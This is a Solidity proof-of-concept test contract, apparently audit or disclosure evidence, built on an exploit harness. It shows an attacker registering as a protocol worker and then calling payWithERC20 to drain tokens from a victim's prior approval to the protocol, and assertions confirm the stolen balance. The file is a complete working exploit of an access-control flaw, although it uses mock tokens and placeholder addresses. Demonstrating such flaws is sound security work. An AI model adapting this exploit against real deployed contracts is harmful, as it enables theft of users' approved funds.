// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_442_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC4);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal protocol configuration: mockToken is an accepted payment token.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves the protocol for normal agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker registers as a protocol worker.
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Worker drains the victim's allowance to itself.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive stolen tokens");
        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim did not lose tokens");
    }
}
